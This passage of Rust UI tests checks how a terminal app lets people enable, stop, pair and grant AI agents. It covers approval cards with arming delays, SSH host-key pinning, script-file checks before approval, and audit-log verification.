        assert!(cx.debug_bounds("agents-review").is_none());
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::On
        );
        // The palette command, from wherever the keyboard is.
        ws.update_in(cx, |ws, window, cx| ws.activate(0, window, cx));
        cx.run_until_parked();
        cx.dispatch_action(StopAllAgents);
        cx.run_until_parked();
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::Stopped
        );
        assert_eq!(
            list_profiles_over(&socket).error,
            Some(myxterm_mcp::wire::ErrorCode::AgentsOff)
        );
        // The STOPPED plate leads back to the review: a mouse click on Allow serves again.
        let plate = cx.debug_bounds("agents-plate").expect("plate");
        cx.simulate_click(plate.center(), Modifiers::none());
        cx.run_until_parked();
        assert!(
            cx.debug_bounds("agents-review").is_some(),
            "the plate reopens the review"
        );
        arm(cx);
        let allow = cx.debug_bounds("agents-review-allow").expect("Allow");
        cx.simulate_click(allow.center(), Modifiers::none());
        cx.run_until_parked();
        assert!(allowed(&ws, cx));
        // Off: the socket goes and the owner lock is free for another window.
        switch(&ws, cx, false);
        assert!(!socket.exists(), "the socket is removed");
        let data = myxterm_sessions::data_dir().unwrap();
        let other = myxterm_agent_service::lock::OwnerLock::try_acquire(&data).unwrap();
        assert!(other.is_some(), "the lock is free while the switch is off");
        drop(other);
        // On again: serving again needs a new review.
        switch(&ws, cx, true);
        assert!(socket.exists());
        assert!(!allowed(&ws, cx));
        assert!(cx.debug_bounds("agents-review").is_some());
    }

    /// The switch, as Settings turns it.
    fn switch(ws: &Entity<Workspace>, cx: &mut VisualTestContext, on: bool) {
        ws.update(cx, |ws, cx| {
            ws.agents_enabled = on;
            ws.agents_switch_changed(cx);
        });
        cx.run_until_parked();
    }

    const TEST_CLIENT: &str = "opencode-7f3a";

    fn pair_test_client() {
        let data = myxterm_sessions::data_dir().unwrap();
        crate::agents_profiles::save_clients(
            &data.join(crate::agents_profiles::CLIENTS_FILE),
            &[crate::agents_profiles::ClientRecord {
                id: TEST_CLIENT.into(),
                name: "OpenCode".into(),
                program: Some("opencode".into()),
                created: "2026-12-19T10:00:00Z".into(),
            }],
        )
        .unwrap();
    }

    /// What a paired agent gets for `list_profiles` through the real endpoint.
    fn list_profiles_over(socket: &std::path::Path) -> myxterm_mcp::wire::ToolResult {
        use myxterm_mcp::wire::{self, IPC_VERSION, ToApp, ToBridge};
        let mut s = std::os::unix::net::UnixStream::connect(socket).unwrap();
        s.set_read_timeout(Some(Duration::from_secs(5))).unwrap();
        let read = |s: &mut std::os::unix::net::UnixStream| -> ToBridge {
            let body = wire::read_frame(s, 1 << 20).unwrap().unwrap();
            wire::parse::<ToBridge>(&body).unwrap()
        };
        wire::write_frame(
            &mut s,
            &ToApp::Hello {
                ipc_version: IPC_VERSION,
                client_id: TEST_CLIENT.into(),
                nonce_b: "ab".repeat(32),
            },
        )
        .unwrap();
        assert!(matches!(read(&mut s), ToBridge::Challenge { .. }));
        wire::write_frame(&mut s, &ToApp::Proof { proof: None }).unwrap();
        assert_eq!(read(&mut s), ToBridge::Welcome);
        wire::write_frame(
            &mut s,
            &ToApp::Call {
                call: 1,
                request: myxterm_mcp::tools::ToolCall::ListProfiles {
                    filter: None,
                    limit: 50,
                    cursor: None,
                },
                progress: false,
            },
        )
        .unwrap();
        match read(&mut s) {
            ToBridge::Result { result, .. } => *result,
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn another_window_serving_is_said_and_can_be_taken_over() {
        in_profile("workspace::agents_ws::ui_tests::elsewhere_child");
    }

    /// Step 3d: another window holds the owner lock: OTHER WINDOW, nothing served; once it lets go, the plate takes
    /// over behind a review (step-3d review S1).
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by another_window_serving_is_said_and_can_be_taken_over"]
    fn elsewhere_child(cx: &mut TestAppContext) {
        use crate::agents_ui::PlateState;
        let (ws, cx) = open(cx, 2);
        cx.update(|window, _| window.activate_window());
        if crate::agents_ui::Unavailable::here(false).is_some() {
            return;
        }
        let data = myxterm_sessions::data_dir().unwrap();
        std::fs::create_dir_all(&data).unwrap();
        let other = myxterm_agent_service::lock::OwnerLock::try_acquire(&data)
            .unwrap()
            .expect("the lock");
        switch(&ws, cx, true);
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::Elsewhere
        );
        assert!(cx.debug_bounds("agents-review").is_none());
        // Still held: a click on the plate changes nothing.
        let plate = cx.debug_bounds("agents-plate").expect("plate");
        cx.simulate_click(plate.center(), Modifiers::none());
        cx.run_until_parked();
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::Elsewhere
        );
        drop(other);
        cx.simulate_click(plate.center(), Modifiers::none());
        cx.run_until_parked();
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::ReviewNeeded
        );
        assert!(cx.debug_bounds("agents-review").is_some());
        // Step-3d review S6: the list changes while it is shown (a client is paired): Allow is refused, the sheet
        // says so and arms again before it allows.
        arm(cx);
        ws.read_with(cx, |ws, _| {
            ws.agents
                .host
                .as_ref()
                .unwrap()
                .service
                .pair_client("codex-1a2b")
        });
        press(cx, CHORD);
        let allowed = |ws: &Entity<Workspace>, cx: &mut VisualTestContext| {
            ws.read_with(cx, |ws, _| {
                ws.agents.host.as_ref().unwrap().service.status().allowed
            })
        };
        assert!(!allowed(&ws, cx));
        assert!(cx.debug_bounds("agents-review-changed").is_some());
        press(cx, CHORD);
        assert!(!allowed(&ws, cx), "armed again from the new list");
        arm(cx);
        press(cx, CHORD);
        assert!(allowed(&ws, cx));
    }

    #[test]
    fn the_agents_page_pairs_clients_and_refuses_unverified_pins() {
        in_profile("workspace::agents_ws::ui_tests::page_child");
    }

    /// Step 3d: the AI agents page adds a client (saved, paired, its snippet shown), removes it, and Add grant…
    /// refuses a profile whose host key no human connection verified in this run (step-3 review M4).
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by the_agents_page_pairs_clients_and_refuses_unverified_pins"]
    fn page_child(cx: &mut TestAppContext) {
        if crate::agents_ui::Unavailable::here(false).is_some() {
            return;
        }
        let data = myxterm_sessions::data_dir().unwrap();
        std::fs::create_dir_all(&data).unwrap();
        let mut store = myxterm_sessions::Store::load(data.join("sessions.toml")).unwrap();
        let mut e = myxterm_sessions::Entry {
            name: "lab-web".into(),
            host: "web.lab.example".into(),
            user: Some("agent".into()),
            agent_notes: Some("restart with systemctl restart web".into()),
            environment: Some("lab".into()),
            kind: myxterm_sessions::Kind::Ssh,
            ..myxterm_sessions::Entry::default()
        };
        e.ssh.engine = Some(myxterm_sessions::Engine::Builtin);
        store.add(e.clone()).unwrap();
        let mut prod = e.clone();
        prod.name = "prod-db".into();
        prod.host = "db.prod.example".into();
        prod.environment = Some("prod".into());
        store.add(prod).unwrap();
        let (ws, cx) = open(cx, 0);
        cx.simulate_resize(gpui::size(px(1024.0), px(1400.0)));
        cx.update(|window, _| window.activate_window());
        switch(&ws, cx, true);
        arm(cx);
        press(cx, CHORD);
        assert!(
            ws.read_with(cx, |ws, _| ws.agents.host.is_some()),
            "serving"
        );
        ws.update_in(cx, |ws, window, cx| ws.activate(0, window, cx));
        cx.dispatch_action(OpenAgentsPage);
        cx.run_until_parked();
        assert!(
            ws.read_with(cx, |ws, _| matches!(
                ws.tabs.get(ws.active_of(MAIN_STRIP)),
                Some(Tab::AgentsPage)
            )),
            "the page is open"
        );
        assert!(
            cx.debug_bounds("agents-page-stop").is_some(),
            "Stop all agents comes first"
        );
        let click = |cx: &mut VisualTestContext, s: String| {
            let b = cx
                .debug_bounds(Box::leak(s.clone().into_boxed_str()))
                .unwrap_or_else(|| panic!("{s} is on screen"));
            cx.simulate_click(b.center(), Modifiers::none());
            cx.run_until_parked();
        };
        let service = |ws: &Entity<Workspace>, cx: &mut VisualTestContext| {
            ws.read_with(cx, |ws, _| ws.agents.host.as_ref().unwrap().service.clone())
        };
        // Review S2: a file that can't be written changes nothing, and the page says so.
        use std::os::unix::fs::PermissionsExt;
        let ro = |on: bool| {
            std::fs::set_permissions(
                &data,
                std::fs::Permissions::from_mode(if on { 0o500 } else { 0o700 }),
            )
            .unwrap()
        };
        ro(true);
        click(cx, "agents-add-opencode".into());
        ro(false);
        assert!(ws.read_with(cx, |ws, _| {
            ws.agents.host.as_ref().unwrap().clients.is_empty()
        }));
        assert!(
            cx.debug_bounds("agents-page-error").is_some(),
            "the failure is said"
        );
        // Add a client for OpenCode: saved first, then paired, and one per program (review S10).
        click(cx, "agents-add-opencode".into());
        assert!(
            cx.debug_bounds("agents-page-error").is_none(),
            "a good write clears it"
        );
        let clients = ws.read_with(cx, |ws, _| ws.agents.host.as_ref().unwrap().clients.clone());
        assert_eq!(clients.len(), 1);
        let id = clients[0].id.clone();
        assert!(
            id.starts_with("opencode-") && id.len() == "opencode-".len() + 8,
            "{id}"
        );
        assert!(service(&ws, cx).is_paired(&id));
        let saved =
            crate::agents_profiles::load_clients(&data.join(crate::agents_profiles::CLIENTS_FILE))
                .unwrap();
        assert_eq!(saved, clients, "saved at once");
        assert!(
            cx.debug_bounds("agents-add-opencode").is_none(),
            "one client per program"
        );
        assert!(
            cx.debug_bounds("agents-snippet").is_some(),
            "its configuration is shown"
        );
        // Add grant…: the profile has no host key verified in this run, so nothing can be saved.
        click(cx, "agents-add-grant".into());
        assert!(
            cx.debug_bounds("agents-draft").is_some(),
            "Add grant opens the sheet"
        );
        let (pid, prod_id) = ws.read_with(cx, |ws, _| {
            let e = ws.store.as_ref().unwrap().entries();
            let id = |n: &str| e.iter().find(|x| x.name == n).unwrap().id.clone();
            (id("lab-web"), id("prod-db"))
        });
        click(cx, format!("agents-draft-profile-{prod_id}"));
        assert!(
            ws.read_with(cx, |ws, _| ws
                .agents
                .page
                .draft
                .as_ref()
                .unwrap()
                .pin_error()
                .is_none()
                && ws.agents.page.draft.as_ref().unwrap().profile().is_none()),
            "a PROD row can't be picked"
        );
        click(cx, format!("agents-draft-profile-{pid}"));
        assert!(ws.read_with(cx, |ws, _| matches!(
            ws.agents.page.draft.as_ref().and_then(|d| d.pin_error()),
            Some(e) if e.contains("web.lab.example")
        )));
        click(cx, "agents-draft-save".into());
        assert!(service(&ws, cx).grants().list().is_empty());
        press(cx, "escape");
        assert!(cx.debug_bounds("agents-draft").is_none());
        // A human connection verified the key: now the grant can be made, and it pins what the sheet showed.
        const KEY: &str =
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";
        myxterm_sshterm::seen_keys::seed_for_tests(
            "web.lab.example",
            22,
            myxterm_ssh::HostKey::from_openssh(KEY).unwrap(),
        );
        click(cx, "agents-add-grant".into());
        click(cx, format!("agents-draft-profile-{pid}"));
        assert!(
            cx.debug_bounds("agents-draft-pin").is_some(),
            "everything pinned is shown"
        );
        assert!(
            cx.debug_bounds("agents-draft-notes").is_some(),
            "the notes for agents are shown before Save (Q8)"
        );
        click(cx, "agents-draft-addresses".into());
        // Review S6 and recheck R1: with the ring on Save, a click into the filter takes the keyboard there; Space
        // and Enter typed in it go into the field and never save.
        let to_save = |cx: &mut VisualTestContext| {
            for _ in 0..32 {
                if ws.read_with(cx, |ws, _| {
                    ws.agents.page.draft.as_ref().unwrap().ring_on_save()
                }) {
                    return;
                }
                press(cx, "tab");
            }
            panic!("Tab never reached Save");
        };
        // With the app's own keys, where Tab is a shortcut (BUG-234).
        cx.update(|_, cx| crate::bindings(cx));
        to_save(cx);
        click(cx, "agents-draft-filter".into());
        press(cx, "space");
        press(cx, "enter");
        cx.simulate_input("x");
        assert!(
            service(&ws, cx).grants().list().is_empty(),
            "nothing saved from the filter"
        );
        assert_eq!(
            ws.read_with(cx, |ws, cx| ws
                .agents
                .page
                .draft
                .as_ref()
                .unwrap()
                .filter_text(cx)),
            "x",
            "the filter has the keyboard"
        );
        assert!(
            ws.read_with(cx, |ws, _| ws
                .agents
                .page
                .draft
                .as_ref()
                .unwrap()
                .addresses()),
            "no other stop was touched"
        );
        to_save(cx);
        press(cx, "enter");
        let grants = service(&ws, cx).grants();
        assert_eq!(grants.list().len(), 1, "saved");
        let g = &grants.list()[0];
        assert_eq!(g.client, id);
        assert!(g.show_addresses, "as clicked");
        assert_eq!(
            g.profiles[0].notes, "restart with systemctl restart web",
            "the grant took its copy"
        );
        assert_eq!(g.profiles[0].target.host_key, KEY);
        assert_eq!(
            myxterm_agent_policy::grants::Grants::load(
                &data.join(myxterm_agent_policy::grants::FILE_NAME)
            )
            .unwrap(),
            grants,
            "the file holds what the service holds"
        );
        assert!(
            cx.debug_bounds("agents-draft").is_none(),
            "the sheet closed"
        );
        // Review M2: a second grant for the same client and profile replaces the first.
        click(cx, "agents-add-grant".into());
        click(cx, format!("agents-draft-profile-{pid}"));
        // Review S1: the session is edited while the sheet is open; Save refuses and shows the new pin.
        ws.update(cx, |ws, _| {
            let store = ws.store.as_mut().unwrap();
            let mut e = store
                .entries()
                .iter()
                .find(|e| e.id == pid)
                .unwrap()
                .clone();
            e.user = Some("other".into());
            store.update(e).unwrap();
        });
        click(cx, "agents-draft-save".into());
        assert!(
            cx.debug_bounds("agents-draft-error").is_some(),
            "the change is said"
        );
        assert_eq!(
            service(&ws, cx).grants().list()[0].id,
            g.id,
            "nothing was replaced"
        );
        click(cx, "agents-draft-save".into());
        let again = service(&ws, cx).grants();
        assert_eq!(
            again.list()[0].profiles[0].target.user,
            "other",
            "the pin now shown"
        );
        assert_eq!(again.list().len(), 1, "one grant per client and profile");
        assert_ne!(again.list()[0].id, g.id);
        assert!(!again.list()[0].show_addresses, "the new one, as shown");
        // A session under this id that sync has just brought: no agent gets it before a person has looked at it
        // (SYNC-001, code review S2).
        let live = |new: bool, ws: &Entity<Workspace>, cx: &mut VisualTestContext| {
            ws.update(cx, |ws, cx| {
                use myxterm_agent_service::Profiles as _;
                let fresh = (
                    myxterm_sync::item::What::Session,
                    pid.clone(),
                    "Laptop".into(),
                );
                let r = myxterm_sync::engine::Report {
                    fresh: new.then_some(fresh).into_iter().collect(),
                    ..Default::default()
                };
                ws.sync_show(r, false, cx);
                let h = ws.agents.host.as_ref().unwrap();
                h.profiles.live(&pid).is_some()
            })
        };
        assert!(!live(true, &ws, cx));
        assert!(live(false, &ws, cx));
        // Step 3e (design 7.3, review 3e M1): the session changes under a grant; the page lists the suspension, and
        // Confirm is two steps: Review new pins… shows in full what would be pinned now, and Confirm these pins
        // resolves again and refuses if anything differs from what was shown.
        let set_user = |ws: &Entity<Workspace>, cx: &mut VisualTestContext, user: &str| {
            ws.update_in(cx, |ws, _, cx| {
                let store = ws.store.as_mut().unwrap();
                let mut e = store
                    .entries()
                    .iter()
                    .find(|e| e.id == pid)
                    .unwrap()
                    .clone();
                e.user = Some(user.into());
                store.update(e).unwrap();
                ws.agents_sync_profiles(cx);
            });
        };
        let file_grants = || {
            myxterm_agent_policy::grants::Grants::load(
                &data.join(myxterm_agent_policy::grants::FILE_NAME),
            )
            .unwrap()
        };
        set_user(&ws, cx, "third");
        service(&ws, cx).recheck_pins();
        cx.run_until_parked();
        let gid = again.list()[0].id.clone();
        assert!(cx.debug_bounds("agents-page-suspended").is_some(), "listed");
        click(cx, format!("agents-confirm-{gid}-{pid}"));
        assert!(
            cx.debug_bounds("agents-confirm-review").is_some(),
            "shown first"
        );
        assert_eq!(
            service(&ws, cx).grants(),
            file_grants(),
            "nothing pinned yet"
        );
        // (b) A second edit after the review: refused, and the review now shows the new values.
        set_user(&ws, cx, "fourth");
        click(cx, "agents-confirm-ok".into());
        assert!(
            cx.debug_bounds("agents-page-error").is_some(),
            "the change is said"
        );
        assert_eq!(
            service(&ws, cx).grants().list()[0].profiles[0].target.user,
            "other",
            "nothing pinned"
        );
        click(cx, "agents-confirm-ok".into());
        assert!(
            cx.debug_bounds("agents-page-suspended").is_none(),
            "cleared"
        );
        let confirmed = service(&ws, cx).grants();
        assert_eq!(confirmed.list()[0].profiles[0].target.user, "fourth");
        assert_eq!(
            confirmed,
            file_grants(),
            "the file holds the confirmed pins"
        );
        // (c) A different host key for a pinned host:port is refused before anything is shown; the file is unchanged.
        set_user(&ws, cx, "fifth");
        service(&ws, cx).recheck_pins();
        cx.run_until_parked();
        const OTHER: &str =
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrn0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl";
        myxterm_sshterm::seen_keys::seed_for_tests(
            "web.lab.example",
            22,
            myxterm_ssh::HostKey::from_openssh(OTHER).unwrap(),
        );
        click(cx, format!("agents-confirm-{gid}-{pid}"));
        assert!(cx.debug_bounds("agents-confirm-review").is_none());
        assert!(cx.debug_bounds("agents-page-error").is_some());
        assert_eq!(confirmed, file_grants(), "unchanged");
        // (d) Back as pinned: nothing differs, so nothing can be confirmed.
        myxterm_sshterm::seen_keys::seed_for_tests(
            "web.lab.example",
            22,
            myxterm_ssh::HostKey::from_openssh(KEY).unwrap(),
        );
        set_user(&ws, cx, "fourth");
        click(cx, format!("agents-confirm-{gid}-{pid}"));
        assert!(cx.debug_bounds("agents-confirm-review").is_some());
        assert!(cx.debug_bounds("agents-confirm-ok").is_none(), "no Confirm");
        // Review 3d-2 S2 / R-S5: Remove with files that can't be written takes effect now, says what comes back at
        // the next start, and Try again writes the files once they can be written.
        ro(true);
        click(cx, format!("agents-remove-{id}"));
        ro(false);
        assert!(!service(&ws, cx).is_paired(&id), "in effect now");
        assert!(
            cx.debug_bounds("agents-page-error").is_some(),
            "the failed write is said"
        );
        assert_eq!(
            crate::agents_profiles::load_clients(&data.join(crate::agents_profiles::CLIENTS_FILE))
                .unwrap()
                .len(),
            1,
            "the file still has it"
        );
        click(cx, "agents-page-retry".into());
        let left = ws.read_with(cx, |ws, _| ws.agents.page.error.clone());
        assert!(left.is_none(), "{left:?}");
        // Remove the client: unpaired, its grant gone, both files follow.
        assert!(!service(&ws, cx).is_paired(&id));
        assert!(service(&ws, cx).grants().list().is_empty());
        assert!(
            crate::agents_profiles::load_clients(&data.join(crate::agents_profiles::CLIENTS_FILE))
                .unwrap()
                .is_empty()
        );
        assert!(
            myxterm_agent_policy::grants::Grants::load(
                &data.join(myxterm_agent_policy::grants::FILE_NAME)
            )
            .unwrap()
            .list()
            .is_empty()
        );
        // Step 3e: the audit section reads the latest records and verifies the chain only when asked.
        assert!(service(&ws, cx).flush_audit(std::time::Duration::from_secs(5)));
        assert!(
            cx.debug_bounds("agents-audit-list").is_none(),
            "nothing read before asked"
        );
        click(cx, "agents-audit-recent".into());
        assert!(cx.debug_bounds("agents-audit-list").is_some());
        let recent = ws.read_with(cx, |ws, _| ws.agents.page.audit_state().1.cloned().unwrap());
        assert!(
            recent.iter().any(|l| l.contains("  client_removed  ")),
            "{recent:?}"
        );
        click(cx, "agents-audit-verify".into());
        cx.run_until_parked();
        let verdict = ws.read_with(cx, |ws, _| ws.agents.page.audit_state().0.cloned());
        assert!(matches!(verdict, Some((_, true))), "{verdict:?}");
    }

    #[test]
    fn a_damaged_grants_file_blocks_the_start_and_is_kept() {
        in_profile("workspace::agents_ws::ui_tests::damaged_child");
    }

    /// Step 3d (review M6): a grants file that fails to load blocks the start and is never overwritten.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by a_damaged_grants_file_blocks_the_start_and_is_kept"]
    fn damaged_child(cx: &mut TestAppContext) {
        use crate::agents_ui::PlateState;
        let (ws, cx) = open(cx, 2);
        if crate::agents_ui::Unavailable::here(false).is_some() {
            return;
        }
        let path = myxterm_sessions::data_dir()
            .unwrap()
            .join(myxterm_agent_policy::grants::FILE_NAME);
        std::fs::write(&path, "this is = not [ a grants file").unwrap();
        ws.update(cx, |ws, cx| {
            ws.agents_enabled = true;
            ws.agents_switch_changed(cx);
        });
        cx.run_until_parked();
        assert!(ws.read_with(cx, |ws, _| ws.agents.host.is_none()));
        assert_eq!(
            ws.read_with(cx, |ws, _| ws.agents_plate_state()),
            PlateState::Failed
        );
        assert_eq!(
            std::fs::read_to_string(&path).unwrap(),
            "this is = not [ a grants file",
            "never overwritten"
        );
        // Settings › AI agents says why, naming the file.
        let why = ws.read_with(cx, |ws, _| ws.agents.not_serving.clone());
        assert!(
            matches!(&why, Some(NotServing::Failed(e)) if e.contains(myxterm_agent_policy::grants::FILE_NAME)),
            "{why:?}"
        );
        // The same for the clients file.
        std::fs::remove_file(&path).unwrap();
        let clients = myxterm_sessions::data_dir()
            .unwrap()
            .join(crate::agents_profiles::CLIENTS_FILE);
        std::fs::write(&clients, "version = 7").unwrap();
        switch(&ws, cx, false);
        switch(&ws, cx, true);
        assert!(ws.read_with(cx, |ws, _| ws.agents.host.is_none()));
        let why = ws.read_with(cx, |ws, _| ws.agents.not_serving.clone());
        assert!(
            matches!(&why, Some(NotServing::Failed(e)) if e.contains(crate::agents_profiles::CLIENTS_FILE)),
            "{why:?}"
        );
        assert_eq!(std::fs::read_to_string(&clients).unwrap(), "version = 7");
    }

    /// 3c recheck gate, step-3d review Q7: every sheet, menu and picker of the workspace is drawn through the one
    /// overlay list, which is what tells an agent card it is covered. A sheet added as a plain child would not be.
    #[test]
    fn every_sheet_goes_through_the_overlay_list() {
        let src = include_str!("workspace.rs");
        for (i, line) in src.lines().enumerate() {
            for pat in [".child(self.", ".children(self."] {
                if let Some(rest) = line.split(pat).nth(1) {
                    let name = rest.split('(').next().unwrap_or_default();
                    assert!(
                        !(name.ends_with("_box")
                            || name.ends_with("_sheet")
                            || name.ends_with("_picker")
                            || name == "context_menu"),
                        "workspace.rs:{}: {name} is drawn outside the overlay list",
                        i + 1
                    );
                }
            }
        }
        assert_eq!(src.matches(".children(overlays)").count(), 1);
    }

    #[test]
    fn a_withdrawn_card_is_not_replaced_unasked() {
        in_profile("workspace::agents_ws::ui_tests::withdrawn_child");
    }

    /// M3: the agent withdraws the card the human was looking at: the tab says so and the next card opens only with
    /// Show next request.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by a_withdrawn_card_is_not_replaced_unasked"]
    fn withdrawn_child(cx: &mut TestAppContext) {
        let (ws, cx) = open(cx, 2);
        let fake = attach(&ws, cx);
        send(&fake, "r1", "p1", cx);
        send(&fake, "r2", "p1", cx);
        let i = agent_tab(&ws, cx);
        show(&ws, i, cx);
        fake.send(AgentEvent::RequestEnded {
            request_id: "r1".into(),
        });
        cx.run_until_parked();
        assert!(cx.debug_bounds("agent-withdrawn").is_some(), "the notice");
        assert!(
            cx.debug_bounds("agent-approve").is_none(),
            "no card in its place"
        );
        assert_eq!(
            count(&fake, |c| matches!(c, Call::Presented(id, _) if id == "r2")),
            0
        );
        let next = cx
            .debug_bounds("agent-show-next")
            .expect("Show next request");
        cx.simulate_click(next.center(), Modifiers::none());
        cx.run_until_parked();
        assert!(cx.debug_bounds("agent-approve").is_some());
        assert_eq!(
            count(&fake, |c| matches!(c, Call::Presented(id, _) if id == "r2")),
            1
        );
    }

    fn checked(content: &[u8], compared: Compared) -> FileCheck {
        FileCheck::Checked(Box::new(CheckedFile {
            file: ScriptFile {
                binding: FileBinding {
                    real_path: "/srv/releases/42/deploy.sh".into(),
                    sha256: [0x5a; 32],
                    size: content.len() as u64,
                },
                modified: Some(1_766_000_000),
                bytes: content.into(),
            },
            at: jiff::Timestamp::now(),
            compared,
        }))
    }

    fn file_card(id: &str, render: u64, file: CardFile) -> Box<ApprovalCard> {
        let mut c = card(id, "oc", "p1", "cd /srv/app && ./deploy.sh");
        c.armed_after = Duration::ZERO;
        c.render = render;
        c.file = file;
        Box::new(c)
    }

    fn with(state: FileCheck) -> CardFile {
        CardFile::File {
            path: "/srv/app/./deploy.sh".into(),
            state,
            refused: None,
        }
    }

    const FILE_CHORD: &str = if cfg!(target_os = "macos") {
        "cmd-i"
    } else {
        "ctrl-i"
    };

    fn approvals(fake: &Fake) -> usize {
        count(fake, |c| {
            matches!(c, Call::Decide(_, _, UserDecision::Approve { .. }))
        })
    }

    fn click(sel: &'static str, cx: &mut VisualTestContext) {
        let at = cx.debug_bounds(sel).unwrap_or_else(|| panic!("{sel}"));
        click_n(cx, at.center(), 1);
    }

    #[test]
    fn a_file_is_checked_read_and_approved_as_checked() {
        in_profile("workspace::agents_ws::ui_tests::file_child");
    }

    /// MCP_SCRIPT_FILES 8: the check needs an armed card and is not a decision; while the file is read nothing can be
    /// approved; the card comes back in its place on a new render that arms again; the viewer covers the card, and
    /// closing it arms again.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by a_file_is_checked_read_and_approved_as_checked"]
    fn file_child(cx: &mut TestAppContext) {
        let (ws, cx) = open(cx, 2);
        let fake = attach(&ws, cx);
        fake.send(AgentEvent::Approval(file_card(
            "r1",
            1,
            with(FileCheck::NotChecked),
        )));
        cx.run_until_parked();
        let i = agent_tab(&ws, cx);
        ws.update_in(cx, |ws, window, cx| ws.activate(i, window, cx));
        cx.update(|window, _| window.activate_window());
        cx.run_until_parked();
        click("agent-file-check", cx);
        assert_eq!(
            count(&fake, |c| matches!(c, Call::Check(..))),
            0,
            "not armed yet: a check sends a saved password"
        );
        arm(cx);
        click("agent-file-check", cx);
        assert_eq!(
            count(
                &fake,
                |c| matches!(c, Call::Check(id, render) if id == "r1" && *render == 1)
            ),
            1
        );
        assert!(decisions(&fake).is_empty(), "a check decides nothing");

        fake.send(AgentEvent::CardChanged(file_card(
            "r1",
            2,
            with(FileCheck::Checking),
        )));
        cx.run_until_parked();
        arm(cx);
        assert!(cx.debug_bounds("agent-file-reading").is_some());
        assert!(cx.debug_bounds("agent-file-check").is_none());
        assert!(cx.debug_bounds("agent-repeat-open").is_none());
        click("agent-approve", cx);
        press(cx, CHORD);
        assert_eq!(approvals(&fake), 0, "nothing is approved while reading");

        fake.send(AgentEvent::CardChanged(file_card(
            "r1",
            3,
            with(checked(b"#!/bin/sh\nexit 0\n", Compared::First)),
        )));
        cx.run_until_parked();
        click("agent-approve", cx);
        assert_eq!(approvals(&fake), 0, "the new render arms from the start");
        arm(cx);
        click("agent-file-show", cx);
        assert!(cx.debug_bounds("agent-file-viewer").is_some());
        assert!(
            matches!(fake.calls.borrow().last(), Some(Call::Hidden(id)) if id == "r1"),
            "the viewer covers the card"
        );
        assert_eq!(
            count(&fake, |c| matches!(c, Call::Shown(id) if id == "r1")),
            1
        );
        press(cx, CHORD);
        assert_eq!(approvals(&fake), 0, "not behind the viewer");
        press(cx, "escape");
        assert!(cx.debug_bounds("agent-file-viewer").is_none());
        press(cx, CHORD);
        assert_eq!(approvals(&fake), 0, "closing it arms again");
        arm(cx);
        // The keyboard path to the viewer and back.
        press(cx, FILE_CHORD);
        assert!(cx.debug_bounds("agent-file-viewer").is_some());
        press(cx, "end");
        press(cx, "pageup");
        press(cx, "escape");
        arm(cx);
        assert_eq!(approvals(&fake), 0);
        // Code review R2 S2: opening and approving before the viewer's first frame.
        let view = ws.read_with(cx, |ws, _| match &ws.tabs[i] {
            Tab::Agent(v) => v.clone(),
            _ => panic!("an agent tab"),
        });
        view.update_in(cx, |v, window, cx| {
            v.file_act_for_test(window, cx);
            v.approve_for_test(cx);
        });
        assert_eq!(approvals(&fake), 0, "in the same frame");
        cx.run_until_parked();
        press(cx, "escape");
        arm(cx);
        press(cx, CHORD);
        assert_eq!(
            decisions(&fake),
            vec![Call::Decide(
                "r1".into(),
                3,
                UserDecision::Approve { repeat: None }
            )]
        );
    }

    #[test]
    fn every_state_of_a_file_fits_and_says_what_it_allows() {
        in_profile("workspace::agents_ws::ui_tests::file_states_child");
    }

    /// Review 21, 23: each state is drawn, the card can still be decided in a 900 × 700 window, a file nobody could
    /// name or read offers no check or no repeating, and a binary file is not shown.
    #[gpui::test]
    #[ignore = "runs in a throw-away profile, started by every_state_of_a_file_fits_and_says_what_it_allows"]
    fn file_states_child(cx: &mut TestAppContext) {
        let (ws, cx) = open(cx, 2);
        cx.simulate_resize(gpui::size(px(900.0), px(700.0)));
        let fake = attach(&ws, cx);
        let old = FileBinding {
            real_path: "/srv/releases/42/deploy.sh".into(),
            sha256: [1; 32],
            size: 7,
        };
        let moved = FileBinding {
            real_path: "/srv/releases/41/deploy.sh".into(),
            ..old.clone()
        };
        let at = jiff::Timestamp::now();
        // (state, block, check, show, repeat)
        let states = [
            (CardFile::NotDetected, false, false, false, true),
            (CardFile::Unclear, true, false, false, false),
            (with(FileCheck::NotChecked), true, true, false, true),
            (
                with(FileCheck::Failed(ReadError::TooLarge)),
                true,
                true,
                false,
                false,
            ),
            (
                with(checked(b"exit 0\n", Compared::First)),
                true,
                false,
                true,
                true,
            ),
            (
                with(checked(b"exit 0\n", Compared::Same { at })),
                true,
                false,
                true,
                true,
            ),
            (
                with(checked(b"exit 0\n", Compared::Changed { at, old })),
                true,
                false,
                true,
                true,
            ),
            (
                with(checked(b"exit 0\n", Compared::Changed { at, old: moved })),
                true,
                false,
                true,
                true,
            ),
            (
                with(checked(b"\x7fELF\0", Compared::First)),
                true,
                false,
                true,
                true,
            ),
            (
                CardFile::File {
                    path: "/srv/app/./deploy.sh".into(),
                    state: FileCheck::NotChecked,
                    refused: Some(at),
                },
                true,
                true,
                false,
                true,
            ),
            // The host's longest path, drawn in codes, twice (code review R2 S3, S4).
            (
                {
                    let long = |c: &str| format!("/srv/{}/x.sh", c.repeat(1300));
                    let FileCheck::Checked(mut k) = checked(
                        b"exit 0\n",
                        Compared::Changed {
                            at,
                            old: FileBinding {
                                real_path: long(" \u{202e}\n"),
                                sha256: [1; 32],
                                size: 7,
                            },
                        },
                    ) else {
                        unreachable!()
                    };
                    k.file.binding.real_path = long("\n\u{202e} ");
                    CardFile::File {
                        path: "/srv/app/./deploy.sh".into(),
